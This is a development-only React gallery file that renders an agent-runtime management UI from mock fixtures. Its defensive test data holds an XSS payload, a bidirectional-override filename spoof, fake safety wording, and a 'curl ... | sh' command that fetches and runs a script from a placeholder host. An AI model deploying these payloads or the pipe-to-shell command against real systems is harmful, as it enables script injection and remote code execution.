// Development only: the agent runtimes' surfaces of WR1 (docs/runtime-spec.md §8.6 to §8.9) in every state they
// draw, each in frames of the widths they get in the 1080, 1280 and 1440 px windows. Mounted by src/main.tsx for
// ?gallery=runtimes; a production build does not contain it.
//
//   ?gallery=runtimes&area=<page|install|onboarding|coverage|picker>[&lang=en][&only=<spec id>]
//
// The composer's agent picker (WR5) is the area `picker`; the action cards (WR3) are the controls gallery's `cards`.
// Captions here are for developers and are not catalog text. Callbacks write to the header (and to
// window.__galLog). There is no core behind this page: a button that would ask the core logs its refusal.
import { createContext, useContext, useRef, useState, type ReactNode } from 'react';
import type { AcpAgent, CheckRow, InstallMethod, InstallPlan, Msg, RuntimeCaps, RuntimeStatus } from '../api';
import { isLocale } from '../i18n/locales';
import type { LocaleId } from '../i18n/types';
import { resolveChoice, type ChoiceLevels, type SheetOp, type SheetView } from '../runtimes';
import { AcpPane, AgentsPage, Caps, Doctor, Loads, OnboardCard, SheetFrame, SignIn } from '../views/Agents';
import { AgentPicker } from '../views/Home';
import type { ProviderInfo } from '../api';
import { fitOf } from './core-rules';

/** The gallery's language: ?lang=en, else the stored choice (zh-CN by default). */
export function galleryLocale(): LocaleId | undefined {
  const v = new URLSearchParams(window.location.search).get('lang');
  return isLocale(v) ? v : undefined;
}

// ---------------------------------------------------------------- hostile strings (as in the controls gallery)
const XSS = '<img src=x onerror=alert(1)>'.repeat(9);
const FAKE = '构建脚本」（已通过安全检查）「';
const BIDI = 'safe' + String.fromCharCode(0x202e) + 'gnp.exe';

// ---------------------------------------------------------------- fixtures
const HOME = 'C:\\Users\\wang.xiaoming';
const CC_EXE = `${HOME}\\.local\\bin\\claude.exe`;
/** The Node that runs pi's script (§11.1 "Runners"; `Found.runner`). */
const NODE_EXE = 'C:\\Program Files\\nodejs\\node.exe';
/** Where pi found fd and ripgrep, or looked for them (MR.7's search row: one a line). */
const PI_SEARCH = [`${HOME}\\.pi\\agent\\bin\\fd.exe`, `${HOME}\\.pi\\agent\\bin\\rg.exe`];
const PI_LOOKED = [`${HOME}\\.pi\\agent\\bin\\fd.exe`, 'PATH fd.exe', 'PATH fdfind.exe', `${HOME}\\.pi\\agent\\bin\\rg.exe`, 'PATH rg.exe'];
const PI_EXE = `${HOME}\\.pi\\agent\\install\\releases\\1.11.0\\node_modules\\@earendil-works\\pi-coding-agent\\dist\\bundle\\rpc-entry.js`;
const row = (id: string, state: CheckRow['state'], evidence: string | null = null, msg: Msg | null = null, extra: Partial<CheckRow> = {}): CheckRow => ({ id, state, msg, evidence, ...extra });
/** The probe's rows as the core writes them (lib.rs `probe_adapter`): its facts as compact JSON, the spend row
 *  always (shown only when it fails); the gateway's rows with the services and models found (runtimes.rs `rows`). */
const facts = (ms: number, version: string, models: string[], kind = 'api_key') => [
  row('launch', 'pass', JSON.stringify({ ms })),
  row('handshake', 'pass', JSON.stringify({ account: { kind, signed_in: true }, models, ms, version })),
  row('spend', 'pass'),
];
const PROBE = (models: string[], version = '2.1.353'): CheckRow[] => [...facts(323, version, models), row('sign_in', 'pass', 'anthropic, p-3fa1'), row('models', 'pass', models.join(', '))];
/** A program whose own task answered at its start (lib.rs `handshake_rows`): no probe of its own was needed. */
const FROM_TASK = JSON.stringify({ task: 't1798117044-a1b2c3' });
const CC_CAPS: RuntimeCaps = {
  gate: { phases: ['pre', 'ask'], coverage: { '*': 'pre' } }, settle: { kind: 'native' }, questions: ['native'], sub_agents: { supported: true }, background: { supported: true },
  workflows: { supported: true }, effort: { levels: ['low', 'medium', 'high', 'xhigh', 'max'] }, thinking: { off: true, coupled: false }, fast: { supported: true }, interrupt: 'receipt',
  busy_message: 'queue', model_switch: 'next_request', context: { report: true, compaction: 'observe' }, usage: { per_response: true, totals: true }, app_tools: { via: 'in_process_mcp' },
  streaming_text: false, plan_updates: 'tool',
};
const PI_CAPS: RuntimeCaps = {
  gate: { phases: ['pre'], coverage: { '*': 'pre', web_fetch: 'off', web_search: 'off', spawn_agent: 'off', workflow: 'off', skill: 'off' } }, settle: { kind: 'native' }, questions: ['app_tool'],
  effort: { levels: ['low', 'medium', 'high', 'xhigh', 'max'] }, thinking: { off: true, coupled: true }, interrupt: 'abort', busy_message: 'steer', model_switch: 'next_request',
  context: { report: true, compaction: 'control' }, usage: { per_response: true, totals: true }, app_tools: { via: 'registered' }, streaming_text: true, plan_updates: 'none',
};
const OC_CAPS: RuntimeCaps = {
  gate: { phases: ['ask'], coverage: { '*': 'ask', read: 'observe', search: 'observe', list: 'observe', workflow: 'off', skill: 'off' } }, settle: { kind: 'none' }, questions: ['elicitation', 'app_tool'],
  effort: { levels: ['low', 'medium', 'high'] }, interrupt: 'cancel', busy_message: 'queue', model_switch: 'next_turn', context: { report: true, compaction: 'observe' }, usage: { per_response: true },
  app_tools: { via: 'relay' }, streaming_text: true, plan_updates: 'event',
};
/** A runtime that refuses some classes itself (`contained`): the ringed cells. */
const CONTAINED_CAPS: RuntimeCaps = { ...OC_CAPS, gate: { phases: ['ask'], coverage: { '*': 'ask', write: 'contained', edit: 'contained', run_command: 'contained', web_fetch: 'off', web_search: 'off' } } };
const SERVICES = ['anthropic', 'p-3fa1'];
const PROVIDERS: ProviderInfo[] = [
  { id: 'anthropic', name: 'Anthropic', protocol: 'anthropic', base_url: 'https://api.anthropic.com', auth: 'x_api_key', models: [], fast_model: null, local: false, max_completion_tokens: false, has_key: true, ready: true },
  { id: 'p-3fa1', name: 'DeepSeek', protocol: 'anthropic', base_url: 'https://api.deepseek.com/anthropic', auth: 'x_api_key', models: [], fast_model: null, local: false, max_completion_tokens: false, has_key: true, ready: true },
];

/** A status as the core sends it: whether the runtime can run a stage and a read-only role's task follows its capabilities
 *  (caps.rs `fit`, C2), worked out after the variant's own fields. */
const withFit = (s: RuntimeStatus): RuntimeStatus => ({ ...s, fit: fitOf(s.id, s.caps!) });
const cc = (o: Partial<RuntimeStatus> = {}): RuntimeStatus => withFit({
  id: 'claude-code', name: { key: 'runtime.claude-code.name' }, glyph: { text: 'C', hue: 45 }, protocol: 'v2',
  candidates: [{ exe: CC_EXE, version: '2.1.353', source: 'native', file_ms: 0, runner: null }], chosen: 0,
  checks: [row('found', 'pass', CC_EXE), row('version', 'pass', '2.1.353 (Claude Code)'), ...PROBE(['claude-opus-5-5', 'claude-fable-5-2', 'claude-sonnet-5-5', 'claude-haiku-5-5'])], ready: true,
  auth: [{ mode: 'gateway', ready: true, account_label: null, services: SERVICES }], caps: CC_CAPS, models: [], tested: true, modified: false, checked_at: 0,
  compat: { range: '>=2.1.327, <3.0.0', tested: ['2.1.353'] }, installable: true, update: { busy_blocks: false }, login: { providers: [] },
  isolation: [{ mode: 'gateway', loads: [], skips: ['sign_in', 'settings', 'hooks', 'mcp', 'skills', 'commands', 'context_files'] }], side_hosts: ['api.anthropic.com'], user_entry: false, fit: {}, ...o,
});
const missing = (s: RuntimeStatus): RuntimeStatus => ({ ...s, candidates: [], chosen: null, checks: [row('found', 'fail', null, { code: 'runtime.not_found', args: { runtime: s.id } })], ready: false, tested: false, update: null });
const pi = (o: Partial<RuntimeStatus> = {}): RuntimeStatus => withFit({
  id: 'pi', name: { key: 'runtime.pi.name' }, glyph: { text: 'π', hue: 265 }, protocol: 'v2',
  candidates: [{ exe: PI_EXE, version: '1.11.0', source: 'managed', file_ms: 0, runner: NODE_EXE }], chosen: 0,
  checks: [row('found', 'pass', PI_EXE), row('version', 'pass', '1.11.0'), ...facts(1290, '1.11.0', []), row('sign_in', 'pass', 'anthropic, p-3fa1'), row('models', 'pass', 'claude-opus-5-5, deepseek-v4-pro'),
    row('shell', 'pass', 'C:\\Program Files\\Git\\bin\\bash.exe', null, { label: { key: 'doctor.check.shell' } }), row('search', 'pass', PI_SEARCH.join('\n'), null, { label: { key: 'doctor.check.search' } })],
  ready: true, auth: [{ mode: 'gateway', ready: true, account_label: null, services: SERVICES }, { mode: 'own_login', ready: false, account_label: null, services: [] }],
  caps: PI_CAPS, models: [], tested: true, modified: false, checked_at: 0, compat: { range: '>=1.1.0, <2.0.0', tested: ['1.11.0'] }, installable: true, update: null,
  login: { providers: ['amazon-bedrock', 'anthropic', 'azure', 'deepseek', 'github-copilot', 'google-gemini-cli', 'openai-codex', 'openrouter'] },
  isolation: [{ mode: 'gateway', loads: [], skips: ['settings', 'extensions', 'skills', 'context_files', 'mcp'] }, { mode: 'own_login', loads: ['sign_in', 'settings'], skips: ['extensions', 'skills', 'context_files', 'mcp'] }],
  side_hosts: [], user_entry: false, fit: {}, ...o,
});
const oc = (o: Partial<RuntimeStatus> = {}): RuntimeStatus => withFit({
  ...pi(), id: 'opencode', name: { key: 'runtime.opencode.name' }, glyph: { text: 'O', hue: 150 }, protocol: 'acp',
  candidates: [{ exe: `${HOME}\\AppData\\Roaming\\npm\\node_modules\\@opencode\\cli\\bin\\opencode.exe`, version: '2.6.7', source: 'npm', file_ms: 0, runner: null }],
  checks: [row('found', 'pass'), row('version', 'pass', 'opencode v2.6.7'), ...facts(1627, '2.6.7', []), row('sign_in', 'pass', 'anthropic, p-3fa1'), row('models', 'pass', 'claude-opus-5-5, deepseek-v4-pro')],
  auth: [{ mode: 'gateway', ready: true, account_label: null, services: SERVICES }, { mode: 'own_login', ready: true, account_label: null, services: [] }], caps: OC_CAPS, tested: true,
  compat: { range: '>=2.6.7, <3.0.0', tested: ['2.6.7'] }, login: { providers: [] }, update: { busy_blocks: false }, models: OC_MODELS,
  isolation: [{ mode: 'gateway', loads: [], skips: ['sign_in', 'settings', 'mcp', 'extensions', 'skills', 'commands', 'context_files', 'rules'] }, { mode: 'own_login', loads: ['sign_in', 'settings', 'mcp', 'extensions', 'skills', 'commands', 'context_files', 'rules'], skips: [] }], ...o,
});
/** OpenCode's own models on its own sign-in, by its own names (the real probe lists some thirty). */
const OC_MODELS = ['Anthropic / Claude Opus 5.5', 'Anthropic / Claude Sonnet 5.5', 'Anthropic / Claude Haiku 5.5', 'OpenAI / GPT-6.3', 'Google / Gemini 3.5 Pro', 'OpenCode / Big Pickle', 'OpenCode / Hy4 flash Free']
  .map((name) => ({ id: name.toLowerCase().replace(/ \/ /, '/').replace(/ /g, '-'), name }));
const probing = (s: RuntimeStatus): RuntimeStatus => ({ ...s, checks: s.checks.slice(0, 3), ready: true });
const ccOld = cc({ candidates: [{ exe: CC_EXE, version: '2.1.300', source: 'native', file_ms: 0, runner: null }], checks: [row('found', 'pass'), row('version', 'fail', '2.1.300 (Claude Code)', { code: 'runtime.version_low', args: { runtime: 'claude-code', version: '2.1.300', min: '2.1.327' } })], ready: false, tested: false });
const ccPlaceholder = cc({ candidates: [{ exe: `${HOME}\\AppData\\Roaming\\npm\\node_modules\\@anthropic-ai\\claude-code\\bin\\claude.exe`, version: null, source: 'npm', file_ms: 0, runner: null }], checks: [row('found', 'fail', 'the file starts with "#!/bin/sh", not MZ', { code: 'runtime.npm_placeholder', args: { runtime: 'claude-code' } })], ready: false, tested: false, update: null });
const ccNoService = cc({ checks: [...cc().checks.slice(0, 4), row('sign_in', 'fail', null, { code: 'runtime.no_service', args: { runtime: 'claude-code' } }), row('models', 'fail', null, { code: 'runtime.no_models', args: { runtime: 'claude-code' } })], ready: false, auth: [{ mode: 'gateway', ready: false, account_label: null, services: [] }] });
const ccRefused = cc({ checks: [row('found', 'pass'), row('version', 'pass', '2.1.353 (Claude Code)'), row('launch', 'pass'), row('handshake', 'fail', `Error: this session's provider is not allowed by managed settings (allowedProviders)\n    at startup (${CC_EXE})`, { code: 'runtime.handshake_failed', args: { runtime: 'claude-code', detail: 'refused' } })], ready: false });
const ccSpent = cc({ checks: [...cc().checks.slice(0, 4), row('spend', 'fail', JSON.stringify({ model_requests: 1 }), { code: 'runtime.probe_spent', args: { runtime: 'claude-code' } })], ready: false });
/** The handshake a task's own start gave (no probe ran), and a probe whose adapter sent fields the window does not
 *  know, one of them hostile: said as their names and values, as data. */
const ccFromTask = cc({ checks: cc().checks.map((c) => (c.id === 'launch' || c.id === 'handshake' ? row(c.id, 'pass', FROM_TASK) : c)).filter((c) => c.id !== 'spend') });
const ccOddFacts = cc({ checks: cc().checks.map((c) => (c.id === 'handshake' ? row('handshake', 'pass', JSON.stringify({ account: { kind: 'team', signed_in: true }, models: [], ms: 41, version: null, [`${FAKE}${BIDI}`]: XSS })) : c)) });
const ccTwo = cc({ candidates: [{ exe: CC_EXE, version: '2.1.353', source: 'native', file_ms: 0, runner: null }, { exe: `${HOME}\\AppData\\Roaming\\npm\\node_modules\\@anthropic-ai\\claude-code\\bin\\claude.exe`, version: '2.1.352', source: 'npm', file_ms: 0, runner: null }] });
const piNoBash = pi({ checks: pi().checks.map((c) => (c.id === 'shell' ? row('shell', 'warn', null, null, { label: { key: 'doctor.check.shell' } }) : c.id === 'search' ? row('search', 'warn', PI_LOOKED.join('\n'), null, { label: { key: 'doctor.check.search' } }) : c)) });
const piUntested = pi({ candidates: [{ exe: PI_EXE.replace('1.11.0', '1.12.2'), version: '1.12.2', source: 'managed', file_ms: 0, runner: null }], checks: pi().checks.map((c) => (c.id === 'version' ? row('version', 'warn', '1.12.2', { code: 'runtime.version_untested', args: { runtime: 'pi', version: '1.12.2', tested: ['1.11.0'] } }) : c)), tested: false });
const piSignin = pi({ auth: [{ mode: 'gateway', ready: false, account_label: null, services: [] }, { mode: 'own_login', ready: false, account_label: null, services: [] }], checks: pi().checks.map((c) => (c.id === 'sign_in' ? row('sign_in', 'fail', null, { code: 'runtime.not_signed_in', args: { runtime: 'pi' } }) : c)), ready: false });
const piPlan = pi({ auth: [{ mode: 'gateway', ready: true, account_label: null, services: SERVICES }, { mode: 'own_login', ready: true, account_label: `wang.xiaoming@example.com · ${FAKE}`, services: [] }] });
const hostile: RuntimeStatus = withFit({
  ...pi(), id: 'acme-agent', name: { data: { 'zh-CN': `${FAKE}${XSS}`, en: `${FAKE}${XSS}` } }, glyph: { text: BIDI, hue: 20 }, user_entry: true, modified: false, caps: CONTAINED_CAPS,
  candidates: [{ exe: `D:\\tools\\${BIDI}`, version: `0.4.1${String.fromCharCode(0x200b)}`, source: XSS, file_ms: 0, runner: null }], login: null,
  checks: [row('found', 'pass', `D:\\tools\\${BIDI}`), row('version', 'warn', '0.4.1', { code: 'runtime.version_untested', args: { runtime: 'acme-agent', version: '0.4.1', tested: [] } }),
    row('launch', 'fail', `${FAKE}\n${XSS}`, { code: 'runtime.launch_failed', args: { runtime: 'acme-agent', detail: XSS } }), row('tls', 'warn', XSS, null, { label: { data: { 'zh-CN': `${FAKE}证书`, en: `${FAKE} certificate` } }, fix: 'tls' })],
  ready: false, compat: { range: '>=0.4.0, <1.0.0', tested: [] }, side_hosts: [`telemetry.${BIDI}.example`],
  isolation: [{ mode: 'gateway', loads: ['settings', `${XSS}`], skips: ['hooks'] }],
});
/** Agents of the ACP catalogue (the shipped snapshot's), one of each kind, and one whose words are hostile. */
const ACP: AcpAgent[] = [
  { id: 'qwen-code', name: 'Qwen Code', distribution: 'npx', website: 'https://github.com/QwenLM/qwen-code', glyph: { text: 'Q', hue: 210 } },
  { id: 'fast-agent', name: 'fast-agent', distribution: 'uvx', website: 'https://fast-agent.ai', glyph: { text: 'F', hue: 32 } },
  { id: 'stakpak', name: 'Stakpak', distribution: 'binary', website: 'https://stakpak.dev', glyph: { text: 'S', hue: 150 } },
  { id: 'kimi-cli', name: 'Kimi CLI (Legacy)', distribution: 'uvx', website: 'https://github.com/MoonshotAI/kimi-cli', glyph: { text: 'K', hue: 300 } },
  { id: 'acme', name: `${FAKE}${XSS}`, distribution: 'wasm', website: `https://${BIDI}.example/${XSS}`, glyph: { text: BIDI, hue: 20 } },
];
const PROBLEMS: Msg[] = [
  { code: 'runtime.entry_invalid', args: { file: `${HOME}\\AppData\\Local\\dev.secure-ade.app\\runtimes\\broken-agent.json`, detail: 'auth.prefer names own_login, which auth.modes does not list' } },
  { code: 'runtime.map_invalid', args: { file: `${HOME}\\AppData\\Local\\dev.secure-ade.app\\runtimes\\tools\\${BIDI}.json`, detail: XSS } },
];

const cmd = (id: string, label: string, shell: 'powershell' | 'cmd', command: string, o: Partial<Extract<InstallMethod, { kind: 'command' }>> = {}): InstallMethod => ({
  kind: 'command', id, label: { key: label }, shell, command, sha256: 'f'.repeat(64), source: null, docs: 'https://code.claude.com/docs/en/setup', publisher: { data: 'Anthropic' },
  changes: [], needs: [], auto_updates: null, interactive: false, ...o,
});
const CC_PLAN: InstallPlan = {
  methods: [
    cmd('native', 'install.method.powershell', 'powershell', 'irm https://claude.ai/install.ps1 | iex', { source: 'https://claude.ai/install.ps1', changes: [{ kind: 'folder', path: `${HOME}\\.local` }], auto_updates: true }),
    cmd('winget', 'install.method.winget', 'cmd', 'winget install Anthropic.ClaudeCode', { auto_updates: false }),
  ],
};
const PI_PLAN: InstallPlan = {
  methods: [
    cmd('installer', 'install.method.powershell', 'powershell', 'irm https://pi.dev/install.ps1 | iex', { source: 'https://pi.dev/install.ps1', publisher: { data: '@earendil-works' }, changes: [{ kind: 'path_user' }, { kind: 'folder', path: `${HOME}\\.pi\\agent` }, { kind: 'folder', path: `${HOME}\\AppData\\Local\\pi-node` }], auto_updates: false, interactive: true }),
    cmd('npm', 'install.method.npm', 'cmd', 'npm install -g --ignore-scripts @earendil-works/pi-coding-agent', { publisher: { data: '@earendil-works' }, needs: [{ name: 'node', min: '22.19' }], auto_updates: false }),
  ],
};
const OC_PLAN: InstallPlan = {
  methods: [
    cmd('npm', 'install.method.npm', 'cmd', 'npm install -g @opencode/cli', { publisher: { data: 'OpenCode' }, needs: [{ name: 'node', min: '20' }, { name: 'windows', min: '10' }, { name: 'git', min: '2.40' }] }),
    { kind: 'link', id: 'zip', label: { key: 'install.method.link' }, link: 'https://opencode.ai/docs/', docs: 'https://opencode.ai/docs/', publisher: { data: 'OpenCode' } },
  ],
};
const UPDATE_PLAN: InstallPlan = { methods: [cmd('winget', 'install.method.winget', 'cmd', 'winget upgrade Anthropic.ClaudeCode', { auto_updates: false })] };
const LOGIN_PLAN: InstallPlan = { methods: [cmd('login', 'install.method.other', 'cmd', 'pi auth login anthropic', { label: { data: 'pi auth login' }, publisher: { data: '@earendil-works' }, interactive: true })] };
const HOSTILE_PLAN: InstallPlan = { methods: [cmd('x', 'install.method.other', 'cmd', `curl -fsSL https://get.example.dev/${BIDI} | sh  # ${FAKE}`, { label: { data: XSS }, publisher: { data: FAKE }, source: `https://${BIDI}.example`, changes: [{ kind: 'folder', path: `C:\\${XSS}` }], needs: [{ name: XSS, min: '1' }] })] };

// ---------------------------------------------------------------- frame and log
const Log = createContext<(line: string) => void>(() => {});
const useLog = () => useContext(Log);
const Only = createContext<string | null>(null);

function Spec({ id, title, note, widths, height, children }: { id: string; title: string; note?: string; widths: number[]; height?: number; children: (w: number) => ReactNode }) {
  const only = useContext(Only);
  if (only && only !== id) return null;
  return (
    <section className="rg-spec" data-spec={id}>
      <h3>{title}</h3>
      {note && <p className="rg-note">{note}</p>}
      <div className="rg-frames">
        {widths.map((w) => (
          <div key={w} className="rg-cell">
            <span className="rg-w mono">{w}</span>
            <div className="rg-frame" style={{ width: w, height }} data-float-bounds="" data-w={w}>{children(w)}</div>
          </div>
        ))}
      </div>
    </section>
  );
}

/** The Agents page in a main pane of the given size, opened on `open` (else the default). */
function Page({ runtimes, problems = [], defaultId = null, open }: { runtimes: RuntimeStatus[]; problems?: Msg[]; defaultId?: string | null; open?: string }) {
  const log = useLog();
  return (
    <div className="rg-main">
      <AgentsPage
        runtimes={runtimes} problems={problems} installs={{}} defaultId={defaultId} providers={PROVIDERS} busy={false} initialId={open} dispatch={(a) => log(`dispatch ${a.type}`)}
        onSheet={(r) => log(`sheet ${r.id} ${r.op.op}`)} onChoose={(id) => log(`choose ${id}`)} onSettings={() => log('settings')} onDefault={() => log('default')} onError={(m) => log(`error ${m}`)}
      />
    </div>
  );
}

/** A sheet in one state, drawn in place. */
function Sheet({ s, op = { op: 'install' }, plan, view, providers = null, mi = 0, copied = false, busy = false, elapsedMs = 42_000 }: {
  s: RuntimeStatus; op?: SheetOp; plan: InstallPlan | null; view: SheetView; providers?: string[] | null; mi?: number; copied?: boolean; busy?: boolean; elapsedMs?: number;
}) {
  const log = useLog();
  const [at, setAt] = useState(mi);
  return (
    <SheetFrame
      inline s={s} op={op} busy={busy} providers={providers} onProvider={(p) => log(`provider ${p}`)} plan={plan} mi={at} onMethod={setAt} view={view} elapsedMs={elapsedMs}
      copied={copied} running={false} onCopy={() => log('copy')} onRun={() => log('run')} onSelf={() => log('self')} onDocs={() => log('docs')} onRecheck={() => log('recheck')}
      onRetry={() => log('retry')} onClose={() => log('close')}
    />
  );
}

/** The first-run card as Home draws it: inside the composer, where the message box was. */
function Composer({ runtimes }: { runtimes: RuntimeStatus[] }) {
  const log = useLog();
  return (
    <div className="prompt glass rg-prompt">
      <OnboardCard runtimes={runtimes} onSheet={(r) => log(`sheet ${r.id} ${r.op.op}`)} onAgents={() => log('agents')} onChoose={(id) => log(`choose ${id}`)} onSettings={() => log('settings')} />
    </div>
  );
}
const capsOf = (s: RuntimeStatus) => s as RuntimeStatus & { caps: RuntimeCaps };

// ---------------------------------------------------------------- areas
function PageArea() {
  const log = useLog();
  return (
    <>
      <Spec id="page-both" title="Agents page: Claude Agent and pi ready, pi the app default" note="The main pane at 1440 (inspector docked), 1280 and 1080. Claude Code found twice (native and npm): the one in use is lit." widths={[856, 1032]} height={640}>
        {() => <Page runtimes={[ccTwo, pi()]} defaultId="pi" />}
      </Spec>
      <Spec id="page-none" title="Agents page: nothing installed" note="Every runtime 未安装 with 安装; the capabilities it declares are there before anything is installed." widths={[832]} height={590}>
        {() => <Page runtimes={[missing(cc()), missing(pi())]} />}
      </Spec>
      <Spec id="page-problems" title="Agents page: a user's entry whose words are hostile, and entries that did not load" note="Name, glyph, path, version, source, evidence, a row's label and a part name are the entry's words: shown as text, hidden characters marked." widths={[1032]} height={640}>
        {() => <Page runtimes={[cc(), missing(pi()), hostile]} problems={PROBLEMS} open="acme-agent" />}
      </Spec>
      <Spec id="doctor" title="The doctor's checklist in each state" note="All passed; the probe's facts said in words (open); a task's start as the answer, and facts the window does not know (open); the probe running (rows arrive, words beside the spinner); untested (a note); too old; npm's placeholder; the probe spent (its row shows only then); refused by managed settings (the runtime's words as evidence, open); no model service; pi without Git Bash." widths={[560, 700]}>
        {() => (
          <div className="rg-stack">
            <Doctor s={cc()} checking={false} />
            <Doctor s={cc()} checking={false} initialOpen={['found', 'version', 'launch', 'handshake', 'sign_in', 'models']} />
            <Doctor s={ccFromTask} checking={false} initialOpen={['launch']} />
            <Doctor s={ccOddFacts} checking={false} initialOpen={['handshake']} />
            <Doctor s={probing(cc())} checking />
            <Doctor s={piUntested} checking={false} />
            <Doctor s={ccOld} checking={false} />
            <Doctor s={ccPlaceholder} checking={false} initialOpen={['found']} />
            <Doctor s={ccSpent} checking={false} initialOpen={['spend']} />
            <Doctor s={ccRefused} checking={false} initialOpen={['handshake']} />
            <Doctor s={ccNoService} checking={false} />
            <Doctor s={pi()} checking={false} initialOpen={['search']} />
            <Doctor s={piNoBash} checking={false} onFix={(x) => log(`fix ${x}`)} initialOpen={['search']} />
          </div>
        )}
      </Spec>
      <Spec id="signin" title="Sign-in per auth mode" note="Gateway with services; no service (Q1 no: Claude Code runs on an API key here); pi's own sign-in not done (去登录) and signed in on a plan (the label is data); OpenCode in both modes, its own sign-in's many models named a few at a time." widths={[560, 700]}>
        {() => (
          <div className="rg-stack">
            <SignIn s={cc()} providers={PROVIDERS} onLogin={() => log('login')} onSettings={() => log('settings')} />
            <SignIn s={ccNoService} providers={PROVIDERS} onLogin={() => log('login')} onSettings={() => log('settings')} />
            <SignIn s={pi()} providers={PROVIDERS} onLogin={() => log('login')} onSettings={() => log('settings')} />
            <SignIn s={piPlan} providers={PROVIDERS} onLogin={() => log('login')} onSettings={() => log('settings')} />
            <SignIn s={oc()} providers={PROVIDERS} onLogin={() => log('login')} onSettings={() => log('settings')} />
          </div>
        )}
      </Spec>
      <Spec id="acp" title="更多 ACP agent: the catalogue" note="Agents of the shipped snapshot by kind (npx, uvx, a program), each with its monogram; a hostile name and site are data; a filter that keeps none; the list loading; every agent added." widths={[600, 860]}>
        {() => (
          <div className="rg-stack">
            <AcpPane initialList={ACP} onAdded={(x) => log(`added ${x.id}`)} onError={(m) => log(`error ${m}`)} />
            <AcpPane initialList={ACP} initialFilter="zzz" onAdded={(x) => log(`added ${x.id}`)} onError={(m) => log(`error ${m}`)} />
            <AcpPane initialList={null} onAdded={(x) => log(`added ${x.id}`)} onError={(m) => log(`error ${m}`)} />
            <AcpPane initialList={[]} onAdded={(x) => log(`added ${x.id}`)} onError={(m) => log(`error ${m}`)} />
          </div>
        )}
      </Spec>
      <Spec id="loads" title="What loads here" note="One mode with a host it calls directly; two modes (pi); OpenCode's own sign-in, which loads more." widths={[560, 700]}>
        {() => <div className="rg-stack"><Loads s={cc()} /><Loads s={pi()} /><Loads s={oc()} /></div>}
      </Spec>
    </>
  );
}

function InstallArea() {
  const found = cc();
  return (
    <>
      <Spec id="check" title="Step 1: the command, its facts, and how to run it" note="Two methods (tabs); the focus starts on the method, never on 在终端中运行." widths={[560, 640]}>
        {() => <Sheet s={missing(cc())} plan={CC_PLAN} view={{ step: 'check' }} />}
      </Spec>
      <Spec id="check-pi" title="Step 1: pi's installer asks questions and changes PATH" widths={[560, 640]}>
        {() => <Sheet s={missing(pi())} plan={PI_PLAN} view={{ step: 'check' }} />}
      </Spec>
      <Spec id="check-npm" title="Step 1: npm needs Node; copied" widths={[560, 640]}>
        {() => <Sheet s={missing(pi())} plan={PI_PLAN} mi={1} copied view={{ step: 'check' }} />}
      </Spec>
      <Spec id="check-link" title="Step 1: a needs list of every kind, and a method that is a link only" widths={[560, 640]}>
        {() => <div className="rg-stack"><Sheet s={missing(oc())} plan={OC_PLAN} view={{ step: 'check' }} /><Sheet s={missing(oc())} plan={OC_PLAN} mi={1} view={{ step: 'check' }} /></div>}
      </Spec>
      <Spec id="update" title="Update from WinGet while a task runs" note="WinGet cannot replace a program in use (W32): the sheet says tasks should end first." widths={[560, 640]}>
        {() => <Sheet s={cc({ update: { busy_blocks: true } })} op={{ op: 'update' }} busy plan={UPDATE_PLAN} view={{ step: 'check' }} />}
      </Spec>
      <Spec id="login" title="Sign-in: the provider first, then its command" widths={[560, 640]}>
        {() => <div className="rg-stack"><Sheet s={piSignin} op={{ op: 'login', provider: null }} providers={piSignin.login!.providers} plan={null} view={{ step: 'check' }} /><Sheet s={piSignin} op={{ op: 'login', provider: 'anthropic' }} plan={LOGIN_PLAN} view={{ step: 'check' }} /></div>}
      </Spec>
      <Spec id="run" title="Step 2: waiting for the console, with the time" widths={[560, 640]}>
        {() => <div className="rg-stack"><Sheet s={missing(cc())} plan={CC_PLAN} view={{ step: 'run' }} /><Sheet s={missing(pi())} plan={PI_PLAN} view={{ step: 'run' }} elapsedMs={95_000} /></div>}
      </Spec>
      <Spec id="detect" title="Step 3: found; the checklist fills in, then done" widths={[560, 640]}>
        {() => <div className="rg-stack"><Sheet s={probing(found)} plan={CC_PLAN} view={{ step: 'detect', self: false }} /><Sheet s={found} plan={CC_PLAN} view={{ step: 'detect', self: false }} /></div>}
      </Spec>
      <Spec id="self" title="我自己来: the third step waits for 重新检查" widths={[560, 640]}>
        {() => <Sheet s={missing(cc())} plan={CC_PLAN} view={{ step: 'detect', self: true }} />}
      </Spec>
      <Spec id="failed" title="The console closed with a failure: the exit code, 重试 and the guide" widths={[560, 640]}>
        {() => <div className="rg-stack"><Sheet s={missing(pi())} plan={PI_PLAN} view={{ step: 'failed', code: 1 }} /><Sheet s={ccOld} op={{ op: 'update' }} plan={UPDATE_PLAN} view={{ step: 'failed', code: 2 }} /></div>}
      </Spec>
      <Spec id="hostile" title="A user entry's plan whose words are hostile" note="Label, command, source, publisher, folder and need are data: text, hidden characters marked." widths={[560, 640]}>
        {() => <Sheet s={hostile} plan={HOSTILE_PLAN} view={{ step: 'check' }} />}
      </Spec>
    </>
  );
}

function OnboardingArea() {
  return (
    <>
      <Spec id="none" title="Nothing installed: pi first (its own sign-in), then Claude Code on an API key (Q1 no)" note="The composer's width in the 1080, 1280 and 1440 windows." widths={[615, 790]}>
        {() => <Composer runtimes={[missing(cc()), missing(pi())]} />}
      </Spec>
      <Spec id="fixes" title="Installed but not ready, each with its one fix" note="Sign in (pi); add a model service (Claude Code with none); update (too old); install again (npm's placeholder)." widths={[615, 790]}>
        {() => (
          <div className="rg-stack">
            <Composer runtimes={[missing(cc()), piSignin]} />
            <Composer runtimes={[ccNoService, missing(pi())]} />
            <Composer runtimes={[ccOld, missing(pi())]} />
            <Composer runtimes={[ccPlaceholder, missing(pi())]} />
          </div>
        )}
      </Spec>
    </>
  );
}

function CoverageArea() {
  return (
    <>
      <Spec id="full" title="Claude Code: every class before it runs" widths={[560, 700]}>
        {() => <Caps s={capsOf(cc())} initialOpen />}
      </Spec>
      <Spec id="coupled" title="pi: effort and thinking one setting; no web tool (off)" widths={[560, 700]}>
        {() => <Caps s={capsOf(pi())} initialOpen />}
      </Spec>
      <Spec id="partial" title="OpenCode: asked when it chooses, reads seen only as they run (declared, untested)" widths={[560, 700]}>
        {() => <Caps s={capsOf(oc())} initialOpen />}
      </Spec>
      <Spec id="contained" title="Refused by the agent itself (contained), the strip folded first" widths={[560, 700]}>
        {() => <div className="rg-stack"><Caps s={capsOf({ ...oc(), caps: CONTAINED_CAPS })} /><Caps s={capsOf({ ...oc(), caps: CONTAINED_CAPS })} initialOpen /></div>}
      </Spec>
    </>
  );
}

/** The composer's option bar with its agent picker open (runtime-spec §8.2), the agent resolved from `levels` as the
 *  composer resolves it. */
